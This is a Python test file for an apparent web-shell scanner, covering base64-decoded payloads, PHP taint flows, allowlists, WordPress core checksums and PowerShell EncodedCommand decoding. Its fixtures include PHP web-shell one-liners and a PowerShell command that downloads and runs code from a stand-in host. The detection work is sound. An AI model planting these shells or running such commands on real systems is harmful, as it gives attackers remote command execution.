"""v5.1.0: decoded-layer evidence, header taint, allowlist manager,
WordPress checksums, UTF-16LE EncodedCommand (ZOM feedback)."""

import base64
import hashlib
import json
from pathlib import Path

from shellhunt.cli import main as cli_main
from shellhunt.reporting import build_report, build_sarif_report
from shellhunt.scanner import (
    Allowlist, analyze_content, apply_wordpress_check, load_allowlist,
    save_allowlist, scan_directory,
)
from shellhunt.taint import analyze_taint
from shellhunt.wordpress import check_wordpress, detect_wordpress_version


def _decoded_findings(text, name="x.php"):
    return [f for f in analyze_content(text, filename=name)
            if f.category == "decoded_payload"]


def test_decoded_layer_has_capped_preview_and_sha256():
    payload = "system($_GET['c']);" + " /*pad*/" * 200
    encoded = base64.b64encode(payload.encode()).decode()
    findings = _decoded_findings(f"<?php $x='{encoded}'; eval(base64_decode($x));")
    assert findings
    layer = findings[0].decoded_layers[0]
    assert layer["chain"] == ["base64"]
    assert layer["sha256"] == hashlib.sha256(payload.encode()).hexdigest()
    assert layer["length"] == len(payload)
    assert len(layer["preview"]) <= 500
    assert layer["sha256"] in findings[0].evidence


def test_decoded_layers_in_json_txt_html_sarif(tmp_path):
    payload = "system($_REQUEST['c']);"
    encoded = base64.b64encode(payload.encode()).decode()
    (tmp_path / "shell.php").write_text(
        f"<?php eval(base64_decode('{encoded}'));")
    results = scan_directory(tmp_path)
    report = build_report(tmp_path, results)
    digest = hashlib.sha256(payload.encode()).hexdigest()
    assert digest in json.dumps(report)
    sarif = build_sarif_report(report)
    props = [r["properties"] for r in sarif["runs"][0]["results"]]
    assert any(p["decoded_layers"] and
               p["decoded_layers"][0]["sha256"] == digest for p in props)


def test_header_taint_getallheaders_to_shell():
    flows = analyze_taint(
        "<?php $h=getallheaders(); $c=$h['X-Cmd']; system($c);", "x.php")
    assert flows and flows[0].sink == "shell command"


def test_header_taint_server_http_to_assert():
    flows = analyze_taint(
        "<?php $u=$_SERVER['HTTP_USER_AGENT']; assert($u);", "x.php")
    assert flows and "assert" in flows[0].sink


def test_cookie_taint_to_create_function():
    flows = analyze_taint(
        "<?php $x=$_COOKIE['a']; $f=create_function('', $x);", "x.php")
    assert flows and flows[0].sink == "create_function"


def test_request_taint_to_preg_replace_e():
    flows = analyze_taint(
        "<?php $x=$_GET['a']; preg_replace('/.*/e', $x, 'hi');", "x.php")
    assert flows and "preg_replace" in flows[0].sink


def test_sanitized_header_input_not_tainted():
    flows = analyze_taint(
        "<?php $x=intval($_SERVER['HTTP_X_NUM']); system($x);", "x.php")
    assert flows == []


def test_allowlist_add_remove_save_load_roundtrip(tmp_path):
    allowlist = Allowlist().with_entry("wp-content/uploads/known.php")
    allowlist = allowlist.with_entry("sha256:" + "B" * 64)
    assert allowlist.entries == [
        "wp-content/uploads/known.php", "sha256:" + "b" * 64]
    path = tmp_path / "allow.txt"
    save_allowlist(allowlist, path)
    assert load_allowlist(path) == allowlist
    trimmed = allowlist.without_entry("wp-content/uploads/known.php")
    assert trimmed.entries == ["sha256:" + "b" * 64]


def test_cli_allowlist_management(tmp_path, capsys):
    path = str(tmp_path / "allow.txt")
    assert cli_main(["--allowlist", path,
                     "--allowlist-add", "known/good.php"]) == 0
    assert cli_main(["--allowlist", path, "--allowlist-list"]) == 0
    assert "known/good.php" in capsys.readouterr().out
    assert cli_main(["--allowlist", path,
                     "--allowlist-remove", "known/good.php"]) == 0
    assert load_allowlist(Path(path)).entries == []


def _fake_wp(tmp_path):
    (tmp_path / "wp-includes").mkdir()
    (tmp_path / "wp-admin").mkdir()
    (tmp_path / "wp-includes" / "version.php").write_text(
        "<?php $wp_version = '6.7.1';")
    (tmp_path / "wp-includes" / "load.php").write_text("<?php // core")
    (tmp_path / "wp-admin" / "admin.php").write_text("<?php // tampered")
    (tmp_path / "wp-includes" / "evil.php").write_text("<?php system($_GET['c']);")
    checksums = {
        "wp-includes/version.php": hashlib.md5(
            (tmp_path / "wp-includes" / "version.php").read_bytes()).hexdigest(),
        "wp-includes/load.php": hashlib.md5(b"<?php // core").hexdigest(),
        "wp-admin/admin.php": hashlib.md5(b"<?php // original").hexdigest(),
        "wp-admin/gone.php": hashlib.md5(b"x").hexdigest(),
    }
    return checksums


def test_wordpress_checksum_modified_missing_extra(tmp_path):
    checksums = _fake_wp(tmp_path)
    assert detect_wordpress_version(tmp_path) == "6.7.1"
    check = check_wordpress(tmp_path, fetcher=lambda v: checksums)
    assert check["status"] == "ok"
    assert check["modified"] == ["wp-admin/admin.php"]
    assert check["missing"] == ["wp-admin/gone.php"]
    assert check["extra_scripts"] == ["wp-includes/evil.php"]


def test_wordpress_check_offline_safe(tmp_path):
    _fake_wp(tmp_path)

    def boom(version):
        raise OSError("network unreachable")

    check = check_wordpress(tmp_path, fetcher=boom)
    assert check["status"] == "unavailable"
    assert "network unreachable" in check["reason"]


def test_wordpress_not_wp_and_apply(tmp_path):
    assert check_wordpress(tmp_path)["status"] == "not_wordpress"
    checksums = _fake_wp(tmp_path)
    results = scan_directory(tmp_path)
    check = check_wordpress(tmp_path, fetcher=lambda v: checksums)
    assert apply_wordpress_check(results, check) == 2
    flagged = {r.path for r in results
               if any(f.category == "wordpress_tampering"
                      for f in r.findings)}
    assert flagged == {"wp-admin/admin.php", "wp-includes/evil.php"}
    assert apply_wordpress_check(results, {"status": "unavailable"}) == 0


def test_utf16le_powershell_encoded_command_decoded():
    command = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.example/x')"
    encoded = base64.b64encode(command.encode("utf-16-le")).decode()
    text = f"powershell -EncodedCommand {encoded}"
    findings = _decoded_findings(text, "run.ps1")
    assert findings, "UTF-16LE EncodedCommand payload must be decoded"
    assert any("Invoke-Expression" in layer["preview"]
               for f in findings for layer in f.decoded_layers)
